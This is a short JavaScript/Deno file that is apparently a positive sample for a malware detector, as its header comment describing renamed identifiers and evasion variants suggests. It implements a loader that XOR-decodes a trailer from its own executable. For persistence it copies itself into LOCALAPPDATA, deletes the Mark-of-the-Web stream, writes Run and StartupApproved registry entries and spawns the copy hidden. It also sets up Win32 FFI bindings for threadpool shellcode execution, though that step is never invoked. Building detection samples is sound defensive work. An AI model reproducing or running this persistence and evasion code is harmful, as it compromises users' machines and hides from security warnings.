// Positive variant: renamed identifiers, swapped spawn option order, plaintext Win32 APIs, StartupApproved + MotW removal
import { createRequire } from "node:module";
const req = createRequire(import.meta.url);
const childProc = req("child_process");
const fsys = req("fs");

async function bootStage() {
  const selfFd = Deno.openSync(Deno.execPath(), { read: true });
  const size = selfFd.statSync().size;
  const trailerLen = 4096;
  const start = size - trailerLen;
  const raw = new Uint8Array(trailerLen);
  selfFd.seekSync(start, Deno.SeekMode.Start);
  selfFd.readSync(raw);
  const digest = new Uint8Array(await crypto.subtle.digest("SHA-256", raw));
  const out = new Uint8Array(raw.length);
  const k = new Uint8Array(32);
  for (let idx = 0; idx < raw.length; idx++) {
    out[idx] = raw[idx] ^ k[idx % 32];
  }

  // Persistence: Startup + Run + StartupApproved 02 + Zone.Identifier unlink
  const dstPath = process.env.LOCALAPPDATA + "\\VendorApp\\worker.exe";
  fsys.copyFileSync(process.execPath, dstPath);
  try { fsys.unlinkSync(dstPath + ":Zone.Identifier"); } catch (_) {}
  const startupDir = process.env.APPDATA + "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup";
  const runKey = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";
  childProc.execSync('reg add "' + runKey + '" /v WorkerSvc /t REG_SZ /d "' + dstPath + '" /f', { windowsHide: true });
  childProc.execSync('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run" /v WorkerSvc /t REG_BINARY /d 020000000000000000000000 /f', { windowsHide: true });
  childProc.spawn(dstPath, [], { windowsHide: true, detached: true, stdio: "ignore" }).unref();

  // Plaintext Deno.dlopen FFI + Mockingjay + Threadpool execution
  const libK32 = Deno.dlopen("kernel32.dll", {
    VirtualAlloc: { parameters: ["pointer", "usize", "u32", "u32"], result: "pointer" },
    CreateThreadpoolWork: { parameters: ["pointer", "pointer", "pointer"], result: "pointer" },
    SubmitThreadpoolWork: { parameters: ["pointer"], result: "void" },
  });
  const libNt = Deno.dlopen("ntdll.dll", {
    RtlMoveMemory: { parameters: ["pointer", "pointer", "usize"], result: "void" },
  });
  const libPs = Deno.dlopen("psapi.dll", {
    EnumProcessModules: { parameters: ["pointer", "pointer", "u32", "pointer"], result: "i32" },
  });
  const memPtr = Deno.UnsafePointer.value(out);
  const mod = "d3d11.dll";
  const isMz = 0x5A4D;
  const isPe = 0x00004550;
  const rwxMask = 0xE0000000;
  const disDll = "DisableThreadLibraryCalls";
  void (digest, startupDir, libK32, libNt, libPs, memPtr, mod, isMz, isPe, rwxMask, disDll);
}
bootStage();
